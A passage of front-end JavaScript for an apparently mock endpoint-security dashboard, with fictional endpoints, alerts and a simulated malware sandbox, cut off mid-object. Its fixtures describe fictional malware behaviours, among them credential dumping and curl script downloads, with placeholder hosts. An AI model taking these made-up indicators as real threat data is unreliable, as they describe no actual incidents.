"use strict";

const HOUR = 60 * 60 * 1000;
const NOW = Date.now();
const ago = hours => NOW - hours * HOUR;
const endpoints = [
  { id: "EP-001", name: "ACME-MBP-042", user: "Olivia Chen", os: "macOS 14.5", group: "Engineering", status: "Healthy", seen: ago(.08), ip: "10.24.8.42", version: "2.4.1" },
  { id: "EP-002", name: "ACME-WIN-018", user: "Marcus Lee", os: "Windows 11", group: "Finance", status: "At risk", seen: ago(.2), ip: "10.24.3.18", version: "2.4.1" },
  { id: "EP-003", name: "ACME-MBP-029", user: "Priya Patel", os: "macOS 14.5", group: "Design", status: "Healthy", seen: ago(.3), ip: "10.24.8.29", version: "2.4.1" },
  { id: "EP-004", name: "ACME-WIN-063", user: "Ethan Brooks", os: "Windows 11", group: "Engineering", status: "Isolated", previousStatus: "Healthy", seen: ago(.5), ip: "10.24.5.63", version: "2.4.0" },
  { id: "EP-005", name: "ACME-LNX-007", user: "Sofia Ramirez", os: "Ubuntu 22.04", group: "Infrastructure", status: "Healthy", seen: ago(1), ip: "10.24.1.7", version: "2.4.1" },
  { id: "EP-006", name: "ACME-MBP-011", user: "Noah Williams", os: "macOS 14.4", group: "Sales", status: "Offline", seen: ago(29), ip: "10.24.9.11", version: "2.3.9" },
  { id: "EP-007", name: "ACME-WIN-037", user: "Ava Morgan", os: "Windows 11", group: "Operations", status: "Healthy", seen: ago(2), ip: "10.24.4.37", version: "2.4.1" },
  { id: "EP-008", name: "ACME-MBP-056", user: "Liam Foster", os: "macOS 14.5", group: "Engineering", status: "Healthy", seen: ago(3), ip: "10.24.8.56", version: "2.4.1" }
];
const alerts = [
  { id: "ALT-1048", title: "Suspicious PowerShell execution", category: "Execution", severity: "Critical", status: "Open", endpoint: "EP-002", created: ago(1.5), description: "An encoded PowerShell command was observed from an unusual parent process.", process: "powershell.exe", technique: "Command and Scripting Interpreter" },
  { id: "ALT-1047", title: "Potential credential access", category: "Credential access", severity: "High", status: "Investigating", endpoint: "EP-004", created: ago(4), description: "A process attempted to access a protected credential store.", process: "rundll32.exe", technique: "OS Credential Dumping" },
  { id: "ALT-1046", title: "Unusual outbound connection", category: "Network", severity: "Medium", status: "Open", endpoint: "EP-001", created: ago(9), description: "A device connected to an uncommon external destination.", process: "curl", technique: "Application Layer Protocol" },
  { id: "ALT-1045", title: "Unsigned binary detected", category: "Execution", severity: "Low", status: "Resolved", endpoint: "EP-003", created: ago(18), resolved: ago(14), description: "An unsigned executable was observed and reviewed by an analyst.", process: "helper.app", technique: "User Execution" },
  { id: "ALT-1044", title: "Suspicious login attempts", category: "Identity", severity: "Medium", status: "Resolved", endpoint: "EP-007", created: ago(32), resolved: ago(25), description: "Multiple failed sign-in attempts were detected on a workstation.", process: "login", technique: "Brute Force" },
  { id: "ALT-1043", title: "Persistence mechanism created", category: "Persistence", severity: "High", status: "Open", endpoint: "EP-005", created: ago(65), description: "A new scheduled task was created outside the normal maintenance window.", process: "cron", technique: "Scheduled Task" },
  { id: "ALT-1042", title: "Unusual file modification", category: "File activity", severity: "Low", status: "Resolved", endpoint: "EP-008", created: ago(120), resolved: ago(100), description: "A sensitive configuration file was modified by an uncommon process.", process: "terminal", technique: "Modify System Image" },
  { id: "ALT-1041", title: "Potential malware detected", category: "Malware", severity: "Critical", status: "Resolved", endpoint: "EP-004", created: ago(240), resolved: ago(225), description: "A file matched a fictional malware signature and was reviewed.", process: "update.exe", technique: "Malicious File" },
  { id: "ALT-1040", title: "Anomalous process activity", category: "Execution", severity: "Medium", status: "Resolved", endpoint: "EP-002", created: ago(450), resolved: ago(440), description: "An application spawned an unexpected child process.", process: "cmd.exe", technique: "Command and Scripting Interpreter" },
  { id: "ALT-1039", title: "Unusual archive creation", category: "Collection", severity: "Low", status: "Resolved", endpoint: "EP-006", created: ago(690), resolved: ago(675), description: "An unusually large archive was created on a workstation.", process: "zip", technique: "Archive Collected Data" }
];
const policies = [
  { id: "POL-01", name: "Standard protection", description: "Baseline protection for all managed devices", scope: "All endpoints", updated: "Oct 21, 2024", enabled: true },
  { id: "POL-02", name: "Enhanced monitoring", description: "Additional visibility for sensitive teams", scope: "Finance", updated: "Oct 18, 2024", enabled: true },
  { id: "POL-03", name: "Server protection", description: "Protection rules for infrastructure workloads", scope: "Infrastructure", updated: "Oct 12, 2024", enabled: true },
  { id: "POL-04", name: "Removable media audit", description: "Monitor removable storage activity", scope: "All endpoints", updated: "Oct 4, 2024", enabled: false }
];
const activities = [
  { time: ago(.5), text: "Endpoint check-in received", detail: "ACME-WIN-063 · Engineering", icon: "monitor" },
  { time: ago(2), text: "Suspicious activity detected", detail: "ACME-WIN-018 · ALT-1048", icon: "alert" },
  { time: ago(5), text: "Alert moved to investigation", detail: "ALT-1047 · Jordan Davis", icon: "search" },
  { time: ago(26), text: "Alert marked as resolved", detail: "ALT-1044 · Jordan Davis", icon: "check" },
  { time: ago(125), text: "Endpoint policy applied", detail: "ACME-MBP-056 · Standard protection", icon: "shield" },
  { time: ago(250), text: "Alert marked as resolved", detail: "ALT-1041 · Jordan Davis", icon: "check" },
  { time: ago(680), text: "Alert marked as resolved", detail: "ALT-1039 · Jordan Davis", icon: "check" }
];
const settings = { notifications: true, digest: false, autoRefresh: true };
const endpointFiles = {
  "EP-001": ["/Users/ochen/Downloads/invoice_viewer.dmg", "/tmp/.cache/upd.sh"],
  "EP-002": ["C:\\Users\\mlee\\AppData\\Local\\Temp\\svc_update.ps1", "C:\\Users\\mlee\\Downloads\\Q3_Report.xlsm"],
  "EP-003": ["/Applications/helper.app/Contents/MacOS/helper"],
  "EP-004": ["C:\\Windows\\Temp\\rundll_loader.dll", "C:\\ProgramData\\update.exe"],
  "EP-005": ["/etc/cron.d/sysupdate", "/usr/local/bin/kworkerd"],
  "EP-006": ["/Users/nwilliams/Desktop/archive_2024.zip"],
  "EP-007": ["C:\\Users\\amorgan\\Downloads\\meeting_notes.docx"],
  "EP-008": ["/Users/lfoster/Projects/build/config.plist"]
};
const sampleProfiles = {
  "svc_update.ps1": { verdict: "Malicious", score: 94, family: "Fictional PowerLoader", behaviors: ["Decodes Base64 payload in memory", "Disables script block logging", "Spawns hidden child process"], network: ["185.0.2.44:443 (fictional)", "cdn-update.example.net"], techniques: ["T1059.001 PowerShell", "T1562 Impair Defenses"] },
  "rundll_loader.dll": { verdict: "Malicious", score: 88, family: "Fictional CredSnatch", behaviors: ["Reads protected credential store", "Injects into lsass-like process", "Writes encrypted blob to disk"], network: ["198.51.100.23:8080 (fictional)"], techniques: ["T1003 OS Credential Dumping", "T1218.011 Rundll32"] },
  "kworkerd": { verdict: "Suspicious", score: 67, family: "Unknown", behaviors: ["Masquerades as kernel worker", "Registers persistence via cron"], network: ["mining-pool.example.org"], techniques: ["T1036 Masquerading", "T1053.003 Cron"] },
  "upd.sh": { verdict: "Suspicious", score: 58, family: "Unknown", behaviors: ["Downloads remote script with curl", "Modifies shell profile"], network: ["paste.example.com"], techniques: ["T1105 Ingress Tool Transfer"] },
  "Q3_Report.xlsm": { verdict: "Suspicious", score: 61, family: "Macro dropper (fictional)", behaviors: ["Contains auto-open VBA macro", "Attempts to launch cmd.exe"], network: [], techniques: ["T1204.002 Malicious File"] }
};
const cleanProfile = { verdict: "Clean", score: 6, family: "—", behaviors: ["No suspicious behavior observed"], network: [], techniques: [] };
const fakeHash = text => {
  let hash = 2166136261;
  let out = "";
  for (let round = 0; round < 8; round++) {
    for (const char of text + round) hash = Math.imul(hash ^ char.charCodeAt(0), 16777619) >>> 0;
    out += hash.toString(16).padStart(8, "0");
  }
  return out;
};
const fileName = path => path.split(/[\\/]/).pop();
let sampleCounter = 3;
const samples = [
  { id: "SBX-0003", endpoint: "EP-004", path: "C:\\ProgramData\\update.exe", status: "Complete", submitted: ago(3), ...{ ...sampleProfiles["rundll_loader.dll"], family: "Fictional DropKit", behaviors: ["Matches fictional malware signature", "Creates autorun registry key"] } },
  { id: "SBX-0002", endpoint: "EP-003", path: "/Applications/helper.app/Contents/MacOS/helper", status: "Complete", submitted: ago(16), ...cleanProfile },
  { id: "SBX-0001", endpoint: "EP-007", path: "C:\\Users\\amorgan\\Downloads\\meeting_notes.docx", status: "Complete", submitted: ago(40), ...cleanProfile }
].map(sample => ({ ...sample, size: `${(fakeHash(sample.path).charCodeAt(0) % 9) + 1}.${fakeHash(sample.path).charCodeAt(3) % 10} MB`, sha256: fakeHash(sample.path) }));
const vmImages = { win10: "Windows 10 22H2 x64 · Office 2019", win11: "Windows 11 23H2 x64 · Office 365", mac14: "macOS 14.5 Sonoma · arm64", ubu22: "Ubuntu 22.04 LTS · x86-64" };
const networkModes = ["Simulated internet", "Proxied internet (egress VPN)", "Offline (no network)"];
const autoVm = endpoint => endpoint.os.startsWith("Windows") ? "win11" : endpoint.os.startsWith("macOS") ? "mac14" : "ubu22";
const envOf = sample => ({ vm: sample.vm || autoVm(endpointById(sample.endpoint)), timeout: sample.timeout || 120, network: sample.netMode || "Simulated internet", interact: sample.interact ?? true });
const STAGES = ["Queued", "Retrieving", "Static analysis", "Detonating", "Post-processing"];
const TIME_SCALE = 20;
function stageCell(sample, prefix = "stage") {
  const index = STAGES.indexOf(sample.status);
  const progress = sample.stageProgress || 0;
  const overall = Math.round(((index + progress) / STAGES.length) * 100);
  const sizeMb = parseFloat(sample.size);
  const extra = {
    Queued: "waiting for a free VM",
    Retrieving: `${(sizeMb * progress).toFixed(1)} / ${sizeMb.toFixed(1)} MB`,
    "Static analysis": "hashing, parsing, YARA",
    Detonating: `${Math.max(0, Math.ceil(envOf(sample).timeout * (1 - progress)))}s left`,
    "Post-processing": "building report"
  }[sample.status];
  return `<div class="stage" id="${prefix}-${sample.id}"><span class="stage-label"><strong>${escapeHtml(sample.status)}</strong> · ${escapeHtml(extra)}</span><div class="score-meter stage-meter" role="progressbar" aria-label="${escapeHtml(sample.status)}" aria-valuenow="${overall}" aria-valuemin="0" aria-valuemax="100"><div class="score-meter-fill progress" style="width:${overall}%"></div></div></div>`;
}
const state = {
  range: "24",
  endpointSearch: "", endpointStatus: "All statuses", endpointOs: "All operating systems",
  alertSearch: "", alertSeverity: "All severities", alertStatus: "All statuses",
  sandboxEndpoint: "EP-002", sandboxPath: "", sandboxVm: "auto", sandboxTimeout: "120", sandboxNetwork: "Simulated internet", sandboxInteract: true,
  deviceRange: "6", live: true, logSearch: "", logLevel: "All levels",
  drawer: null,
  enroll: null
};
const routes = ["overview", "endpoints", "alerts", "policies", "sandbox", "settings"];
const main = document.querySelector("#main-content");
const overlay = document.querySelector("#overlay-root");
const sidebar = document.querySelector("#sidebar");
let lastFocused = null;
let toastTimer;
let referenceTime = NOW;

const icon = name => `<svg class="icon" aria-hidden="true"><use href="#i-${name}"></use></svg>`;
const escapeHtml = value => String(value).replace(/[&<>"']/g, char => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" })[char]);
const badge = value => `<span class="badge ${value.toLowerCase().replace(/\s+/g, "-")}">${escapeHtml(value)}</span>`;
const endpointById = id => endpoints.find(endpoint => endpoint.id === id);
const withinRange = time => time >= referenceTime - Number(state.range) * HOUR && time <= referenceTime;
const formatTime = time => {
  const minutes = Math.max(1, Math.floor((Date.now() - time) / 60000));
  if (minutes < 60) return `${minutes}m ago`;
  const hours = Math.floor(minutes / 60);
  if (hours < 24) return `${hours}h ago`;
  return `${Math.floor(hours / 24)}d ago`;
};
const options = (values, selected) => values.map(value => `<option${value === selected ? " selected" : ""}>${escapeHtml(value)}</option>`).join("");
const showToast = message => {
  const toast = document.querySelector("#toast");
  toast.textContent = message;
  toast.classList.add("show");
  clearTimeout(toastTimer);
  toastTimer = setTimeout(() => toast.classList.remove("show"), 3500);
};
const heading = (eyebrow, title, description, actions = "") => `<div class="page-heading"><div><p class="eyebrow">${eyebrow}</p><h1>${title}</h1><p class="page-description">${description}</p></div><div class="heading-actions">${actions}</div></div>`;
const section = (title, subtitle = "", right = "") => `<div class="section-heading"><div><h2>${title}</h2>${subtitle ? `<p>${subtitle}</p>` : ""}</div>${right}</div>`;
const link = (route, text) => `<a class="link-button" href="#${route}">${text} ${icon("arrow")}</a>`;
const select = (id, label, values, selected) => `<select class="select" id="${id}" aria-label="${label}">${options(values, selected)}</select>`;
const search = (id, label, value, placeholder) => `<label class="search-box">${icon("search")}<input type="search" id="${id}" aria-label="${label}" placeholder="${placeholder}" value="${escapeHtml(value)}"></label>`;
const empty = text => `<div class="empty"><strong>Nothing to show</strong>${text}</div>`;

function alertRows(items) {
  if (!items.length) return `<tr><td colspan="5">${empty("No alerts match this view.")}</td></tr>`;
  return items.map(alert => `<tr class="clickable" tabindex="0" role="button" data-detail="alert" data-id="${alert.id}" aria-label="View alert ${escapeHtml(alert.title)}">
    <td><span class="cell-primary">${escapeHtml(alert.title)}</span><span class="cell-secondary">${alert.id} · ${escapeHtml(alert.category)}</span></td>
    <td>${badge(alert.severity)}</td><td>${escapeHtml(endpointById(alert.endpoint).name)}</td><td>${badge(alert.status)}</td><td>${formatTime(alert.created)}</td></tr>`).join("");
}
function alertTable(items, footer = "") {
  return `<div class="table-wrap"><table><thead><tr><th>Alert</th><th>Severity</th><th>Endpoint</th><th>Status</th><th>Detected</th></tr></thead><tbody>${alertRows(items)}</tbody></table></div>${footer}`;
}
function metric(title, value, foot, iconName) {
  return `<div class="metric"><div class="metric-top">${title}${icon(iconName)}</div><div class="metric-value">${value}</div><div class="metric-foot">${foot}</div></div>`;
}
function chart() {
  const range = Number(state.range);
  const start = referenceTime - range * HOUR;
  const bucketCount = 6;
  const detected = Array(bucketCount).fill(0);
  const resolved = Array(bucketCount).fill(0);
  const bucket = time => Math.min(bucketCount - 1, Math.floor((time - start) / (range * HOUR / bucketCount)));
  alerts.forEach(alert => {
    if (withinRange(alert.created)) detected[bucket(alert.created)]++;
    if (alert.resolved && withinRange(alert.resolved)) resolved[bucket(alert.resolved)]++;
  });
  const max = Math.max(2, ...detected, ...resolved);
  const x = index => 40 + index * 100;
  const y = value => 155 - (value / max) * 125;
  const grid = [0, .5, 1].map(fraction => `<line class="grid-line" x1="40" x2="540" y1="${y(max * fraction)}" y2="${y(max * fraction)}"></line><text x="30" y="${y(max * fraction) + 4}" text-anchor="end">${Number((max * fraction).toFixed(1))}</text>`).join("");
  const line = (values, cls, color) => `<polyline class="line ${cls}" points="${values.map((value, index) => `${x(index)},${y(value)}`).join(" ")}"></polyline>${values.map((value, index) => `<circle class="chart-point" cx="${x(index)}" cy="${y(value)}" r="3" stroke="${color}"></circle>`).join("")}`;
  const labels = Array.from({ length: bucketCount }, (_, index) => {
    const unit = range === 24 ? "h" : "d";
    const divisor = range === 24 ? 1 : 24;
    const from = Number(((range - index * range / bucketCount) / divisor).toFixed(1));
    const to = Number(((range - (index + 1) * range / bucketCount) / divisor).toFixed(1));
    return `<text x="${x(index)}" y="183" text-anchor="middle">${from}–${to}${unit} ago</text>`;
  }).join("");
  return `<svg class="chart" viewBox="0 0 580 190" role="img" aria-label="Alert trend for the selected time range: ${detected.reduce((a, b) => a + b, 0)} detected and ${resolved.reduce((a, b) => a + b, 0)} resolved"><g>${grid}${line(detected, "line-alert", "#83b4e8")}${line(resolved, "line-resolved", "#d3a64a")}${labels}</g></svg>`;
}
function posture() {
  const categories = [
    { name: "Healthy", color: "green", hex: "#3fb950" },
    { name: "At risk", color: "yellow", hex: "#d3a64a" },
    { name: "Isolated", color: "red", hex: "#f07178" },
    { name: "Offline", color: "gray", hex: "#6e7681" }
  ].map(item => ({ ...item, count: endpoints.filter(endpoint => endpoint.status === item.name).length }));
  return `<div class="posture"><div class="posture-total"><strong>${endpoints.length}</strong><span>total endpoints</span></div><div class="posture-copy">Current status across your environment</div><div class="segmented-bar" aria-hidden="true">${categories.map(item => `<span style="width:${item.count / endpoints.length * 100}%;background:${item.hex}"></span>`).join("")}</div><div class="posture-list">${categories.map(item => `<div class="posture-row"><span class="status-dot ${item.color}"></span>${item.name}<strong>${item.count}</strong><small>${Math.round(item.count / endpoints.length * 100)}%</small></div>`).join("")}</div></div>`;
}
function overview() {
  const recent = alerts.filter(alert => withinRange(alert.created));
  const resolved = alerts.filter(alert => alert.resolved && withinRange(alert.resolved));
  const active = recent.filter(alert => alert.status !== "Resolved");
  const healthy = endpoints.filter(endpoint => endpoint.status === "Healthy").length;
  const activity = activities.filter(item => withinRange(item.time)).sort((a, b) => b.time - a.time).slice(0, 4);
  return `${heading("Workspace overview", "Security overview", "Your environment at a glance. Here's what's happening across your endpoints.", `<label class="sr-only" for="time-range">Overview time range</label><span class="range-control">${icon("clock")}<select class="select" id="time-range" aria-label="Overview time range"><option value="24"${state.range === "24" ? " selected" : ""}>Last 24 hours</option><option value="168"${state.range === "168" ? " selected" : ""}>Last 7 days</option><option value="720"${state.range === "720" ? " selected" : ""}>Last 30 days</option></select></span>`)}
    <div class="overview-intro"><span class="status-dot green"></span> YOUR SECURITY POSTURE <span class="intro-line"></span><span class="intro-caption">MOCK ENVIRONMENT</span></div>
    <div class="metrics">
      ${metric("Total endpoints", endpoints.length, `<span class="good">${healthy} healthy</span> · current status`, "monitor")}
      ${metric("Alerts detected", recent.length, "Detected in selected range", "alert")}
      ${metric("Active alerts", active.length, `<span class="bad">${active.filter(alert => alert.severity === "Critical").length} critical</span> · detected in range`, "bell")}
      ${metric("Alerts resolved", resolved.length, `<span class="good">Resolved</span> in selected range`, "check")}
    </div>
    ${section("Environment activity", "A closer look at your security signals", '<span class="section-note">Live data is not connected</span>')}
    <div class="dashboard-grid">
      <div class="panel chart-panel"><div class="panel-header"><div><h2 class="panel-title">Alert activity</h2><p class="panel-subtitle">Detections and resolutions over time</p></div><div class="chart-legend"><span><i class="legend-dot"></i>Detected</span><span><i class="legend-dot yellow"></i>Resolved</span></div></div><div class="chart-wrap">${chart()}</div></div>
      <div class="panel"><div class="panel-header"><div><h2 class="panel-title">Endpoint health</h2><p class="panel-subtitle">Current device status</p></div>${icon("more")}</div>${posture()}</div>
    </div>
    ${section("Recent alerts", "Prioritize and investigate the latest detections", link("alerts", "View all alerts"))}
    <div class="lower-grid"><div class="panel">${alertTable(recent.slice(0, 4), `<div class="table-footer"><span>Showing ${Math.min(recent.length, 4)} of ${recent.length} alerts in range</span>${link("alerts", "All alerts")}</div>`)}</div>
      <div class="panel"><div class="panel-header"><div><h2 class="panel-title">Recent activity</h2><p class="panel-subtitle">Latest workspace events</p></div></div><div class="activity-list">${activity.length ? activity.map(item => `<div class="activity-item"><span class="activity-icon">${icon(item.icon)}</span><div class="activity-copy">${escapeHtml(item.text)}<small>${escapeHtml(item.detail)} · ${formatTime(item.time)}</small></div></div>`).join("") : empty("No activity in this time range.")}</div></div></div>`;
}
function endpointsView() {
  const query = state.endpointSearch.trim().toLowerCase();
  const filtered = endpoints.filter(endpoint => [endpoint.name, endpoint.user, endpoint.group, endpoint.os, endpoint.id].some(value => value.toLowerCase().includes(query)) && (state.endpointStatus === "All statuses" || endpoint.status === state.endpointStatus) && (state.endpointOs === "All operating systems" || endpoint.os.startsWith(state.endpointOs)));
  const rows = filtered.length ? filtered.map(endpoint => `<tr class="clickable" tabindex="0" role="button" data-endpoint="${endpoint.id}" aria-label="View endpoint ${escapeHtml(endpoint.name)}"><td><span class="cell-primary">${escapeHtml(endpoint.name)}</span><span class="cell-secondary">${endpoint.id}</span></td><td>${escapeHtml(endpoint.user)}</td><td>${escapeHtml(endpoint.os)}</td><td>${escapeHtml(endpoint.group)}</td><td>${badge(endpoint.status)}</td><td>${formatTime(endpoint.seen)}</td></tr>`).join("") : `<tr><td colspan="6">${empty("Try adjusting your search or filters.")}</td></tr>`;
  return `${heading("Asset inventory", "Endpoints", "View and manage the devices in your environment.", `<button class="button primary" id="add-endpoint" type="button">${icon("plus")} Add endpoint</button>`)}
    <div class="metrics compact-metrics">${metric("Total endpoints", endpoints.length, "Managed devices", "monitor")}${metric("Healthy", endpoints.filter(item => item.status === "Healthy").length, `<span class="good">Reporting normally</span>`, "check")}${metric("Needs attention", endpoints.filter(item => item.status === "At risk" || item.status === "Isolated").length, `<span class="warning">At risk or isolated</span>`, "alert")}${metric("Offline", endpoints.filter(item => item.status === "Offline").length, "Not currently reporting", "clock")}</div>
    ${section("Endpoint inventory", "All devices in your workspace")}
    <div class="panel"><div class="toolbar">${search("endpoint-search", "Search endpoints", state.endpointSearch, "Search endpoints, users, or groups...")}<span class="toolbar-spacer"></span>${select("endpoint-status", "Filter endpoints by status", ["All statuses", "Healthy", "At risk", "Isolated", "Offline"], state.endpointStatus)}${select("endpoint-os", "Filter endpoints by operating system", ["All operating systems", "macOS", "Windows", "Ubuntu"], state.endpointOs)}</div>
    <div class="table-wrap"><table><thead><tr><th>Endpoint</th><th>User</th><th>Operating system</th><th>Group</th><th>Status</th><th>Last seen</th></tr></thead><tbody>${rows}</tbody></table></div><div class="table-footer"><span>Showing ${filtered.length} of ${endpoints.length} endpoints</span><span>Fictional inventory</span></div></div>`;
}
function alertsView() {
  const query = state.alertSearch.trim().toLowerCase();
  const filtered = alerts.filter(alert => [alert.title, alert.id, alert.category, endpointById(alert.endpoint).name].some(value => value.toLowerCase().includes(query)) && (state.alertSeverity === "All severities" || alert.severity === state.alertSeverity) && (state.alertStatus === "All statuses" || alert.status === state.alertStatus));
  return `${heading("Threat management", "Alerts", "Review and investigate detections across your environment.")}
    <div class="metrics compact-metrics">${metric("All alerts", alerts.length, "Fictional detections", "bell")}${metric("Open", alerts.filter(item => item.status === "Open").length, `<span class="warning">Awaiting review</span>`, "alert")}${metric("Investigating", alerts.filter(item => item.status === "Investigating").length, "Currently in review", "search")}${metric("Resolved", alerts.filter(item => item.status === "Resolved").length, `<span class="good">Review completed</span>`, "check")}</div>
    ${section("Alert queue", "Investigate the signals that matter")}
    <div class="panel"><div class="toolbar">${search("alert-search", "Search alerts", state.alertSearch, "Search alerts or endpoints...")}<span class="toolbar-spacer"></span>${select("alert-severity", "Filter alerts by severity", ["All severities", "Critical", "High", "Medium", "Low"], state.alertSeverity)}${select("alert-status", "Filter alerts by status", ["All statuses", "Open", "Investigating", "Resolved"], state.alertStatus)}</div>${alertTable(filtered, `<div class="table-footer"><span>Showing ${filtered.length} of ${alerts.length} alerts</span><span>Fictional detections</span></div>`)}</div>`;
}
function policiesView() {
  return `${heading("Protection configuration", "Policies", "Manage the protection policies assigned to your endpoints.")}
    ${section("Protection policies", "Policy changes are simulated and apply only to this session")}
    <div class="panel"><div class="table-wrap"><table><thead><tr><th>Policy</th><th>Scope</th><th>Last updated</th><th>Status</th><th>Enabled</th></tr></thead><tbody>${policies.map(policy => `<tr><td><div class="policy-name"><span class="policy-icon">${icon("shield")}</span><span><span class="cell-primary">${escapeHtml(policy.name)}</span><span class="cell-secondary">${escapeHtml(policy.description)}</span></span></div></td><td>${escapeHtml(policy.scope)}</td><td>${policy.updated}</td><td>${badge(policy.enabled ? "Active" : "Disabled")}</td><td><button class="toggle" type="button" role="switch" aria-checked="${policy.enabled}" aria-label="Enable ${escapeHtml(policy.name)} (simulated)" data-policy="${policy.id}"><span></span></button></td></tr>`).join("")}</tbody></table></div><div class="table-footer"><span>${policies.length} policies</span><span>Changes are mock only</span></div></div>`;
}
function sandboxView() {
  const endpoint = endpointById(state.sandboxEndpoint);
  const files = endpointFiles[endpoint.id] || [];
  const verdictBadge = sample => sample.status === "Complete" ? badge(sample.verdict) : sample.status === "Failed" ? badge("Failed") : stageCell(sample);
  const rows = samples.length ? samples.map(sample => `<tr class="clickable" tabindex="0" role="button" data-detail="sample" data-id="${sample.id}" aria-label="View sandbox report for ${escapeHtml(fileName(sample.path))}"><td><span class="cell-primary">${escapeHtml(fileName(sample.path))}</span><span class="cell-secondary">${sample.id} · ${sample.sha256.slice(0, 12)}…</span></td><td><span class="cell-primary">${escapeHtml(endpointById(sample.endpoint).name)}</span><span class="cell-secondary">${escapeHtml(vmImages[envOf(sample).vm].split(" · ")[0])}</span></td><td>${verdictBadge(sample)}</td><td>${sample.status === "Complete" ? `<span class="score score-${sample.verdict.toLowerCase()}">${sample.score}/100</span>` : "—"}</td><td>${formatTime(sample.submitted)}</td><td>${sample.status === "Complete" ? `<a class="report-link mono" href="#sandbox/${reportId(sample)}" aria-label="Open full analysis ${reportId(sample)} for ${escapeHtml(fileName(sample.path))}">${reportId(sample)} ${icon("arrow")}</a>` : `<span class="report-pending mono">${sample.status === "Failed" ? "—" : "······"}</span>`}</td></tr>`).join("") : `<tr><td colspan="6">${empty("No files have been submitted yet.")}</td></tr>`;
  const complete = samples.filter(sample => sample.status === "Complete");
  return `${heading("Threat analysis", "Malware sandbox", "Pull a file from any endpoint and detonate it in an isolated analysis environment.")}
    <div class="info-callout sandbox-banner">${icon("lock")} Dummy page. File retrieval and detonation are simulated with fictional results; no file is copied from any device and nothing is executed.</div>
    <div class="metrics compact-metrics">${metric("Submissions", samples.length, "Files sent to sandbox", "file")}${metric("Malicious", complete.filter(item => item.verdict === "Malicious").length, `<span class="bad">Confirmed threats</span>`, "alert")}${metric("Suspicious", complete.filter(item => item.verdict === "Suspicious").length, `<span class="warning">Needs review</span>`, "search")}${metric("In progress", samples.filter(item => item.status !== "Complete" && item.status !== "Failed").length, "Retrieving or analyzing", "clock")}</div>
    ${section("Retrieve file from endpoint", "Choose an endpoint, a file path, and the analysis environment")}
    <div class="panel"><form class="sandbox-form" id="sandbox-form">
      <label class="field"><span>Endpoint</span><select class="select" id="sandbox-endpoint">${endpoints.map(item => `<option value="${item.id}"${item.id === endpoint.id ? " selected" : ""}>${escapeHtml(item.name)} — ${escapeHtml(item.status)}</option>`).join("")}</select></label>
      <label class="field field-grow"><span>File path</span><input class="text-input" id="sandbox-path" autocomplete="off" placeholder="${endpoint.os.startsWith("Windows") ? "C:\\path\\to\\file.exe" : "/path/to/file"}" value="${escapeHtml(state.sandboxPath)}"></label>
      <div class="sandbox-options">
        <label class="field"><span>Analysis VM</span><select class="select" id="sandbox-vm"><option value="auto"${state.sandboxVm === "auto" ? " selected" : ""}>Auto — ${escapeHtml(vmImages[autoVm(endpoint)])}</option>${Object.entries(vmImages).map(([key, label]) => `<option value="${key}"${state.sandboxVm === key ? " selected" : ""}>${escapeHtml(label)}</option>`).join("")}</select></label>
        <label class="field"><span>Detonation time</span><select class="select" id="sandbox-timeout">${[["60", "60 seconds"], ["120", "2 minutes"], ["300", "5 minutes"]].map(([value, label]) => `<option value="${value}"${state.sandboxTimeout === value ? " selected" : ""}>${label}</option>`).join("")}</select></label>
        <label class="field"><span>Network</span><select class="select" id="sandbox-network">${networkModes.map(mode => `<option${state.sandboxNetwork === mode ? " selected" : ""}>${mode}</option>`).join("")}</select></label>
        <label class="check-field"><input type="checkbox" id="sandbox-interact"${state.sandboxInteract ? " checked" : ""}> Emulate user activity</label>
        <button class="button primary" type="submit">${icon("download")} Pull &amp; analyze (simulated)</button>
      </div>
    </form>
    <div class="suggested"><span>Suggested files on ${escapeHtml(endpoint.name)}:</span>${files.map(path => `<button type="button" class="chip" data-suggest="${escapeHtml(path)}">${icon("file")}${escapeHtml(path)}</button>`).join("") || "<em>None</em>"}</div></div>
    ${section("Analysis queue", "Click a submission for a summary, or its report ID for the full analysis")}
    <div class="panel"><div class="table-wrap"><table><thead><tr><th>File</th><th>Source endpoint</th><th>Verdict</th><th>Threat score</th><th>Submitted</th><th>Report</th></tr></thead><tbody>${rows}</tbody></table></div><div class="table-footer"><span>${samples.length} submissions</span><span>Detonation time compressed ${TIME_SCALE}× for the demo · fictional results</span></div></div>`;
}
function settingsView() {
  const setting = (key, title, description) => `<div class="setting-row"><div><strong>${title}</strong><p>${description}</p></div><button class="toggle" type="button" role="switch" aria-checked="${settings[key]}" aria-label="${title} (simulated)" data-setting="${key}"><span></span></button></div>`;
  return `${heading("Workspace configuration", "Settings", "Manage your workspace preferences and notification settings.")}
    <div class="settings-grid"><div class="panel"><div class="panel-header"><div><h2 class="panel-title">Notification preferences</h2><p class="panel-subtitle">Choose which updates appear in this prototype</p></div></div><div class="settings-content">${setting("notifications", "Alert notifications", "Show notifications for new security alerts.")}${setting("digest", "Daily activity digest", "Receive a summary of workspace activity.")}${setting("autoRefresh", "Automatic refresh", "Keep dashboard views up to date.")}<div class="info-callout">These controls are simulated. No notifications are sent and no background monitoring is performed.</div></div></div>
    <div class="panel"><div class="panel-header"><div><h2 class="panel-title">Workspace details</h2><p class="panel-subtitle">Your current demo environment</p></div>${icon("lock")}</div><div class="settings-content"><dl class="detail-list"><div><dt>Workspace</dt><dd>Acme Corporation</dd></div><div><dt>Plan</dt><dd>Enterprise demo</dd></div><div><dt>Role</dt><dd>Administrator</dd></div><div><dt>Data source</dt><dd>Fictional fixtures</dd></div></dl><p class="drawer-note">Settings reset when you refresh or close this page.</p></div></div></div>`;
}
const STEP = 5 * 60 * 1000;
const HISTORY_HOURS = 48;
const hardware = {
  "EP-001": { cpu: "Apple M3 Pro", cores: 12, base: 3.2, boost: 4.05, ram: 36, idleTemp: 36, cpuMean: 24, memMean: 58, netMean: 18, volumes: [{ name: "Macintosh HD", total: 1000, used: 612 }] },
  "EP-002": { cpu: "Intel Core i7-1365U", cores: 10, base: 1.8, boost: 5.2, ram: 16, idleTemp: 42, cpuMean: 34, memMean: 71, netMean: 12, spikeAfter: ago(1.6), volumes: [{ name: "C:", total: 512, used: 471 }, { name: "D:", total: 1000, used: 380 }] },
  "EP-003": { cpu: "Apple M2", cores: 8, base: 3.0, boost: 3.5, ram: 16, idleTemp: 34, cpuMean: 30, memMean: 64, netMean: 22, volumes: [{ name: "Macintosh HD", total: 512, used: 298 }] },
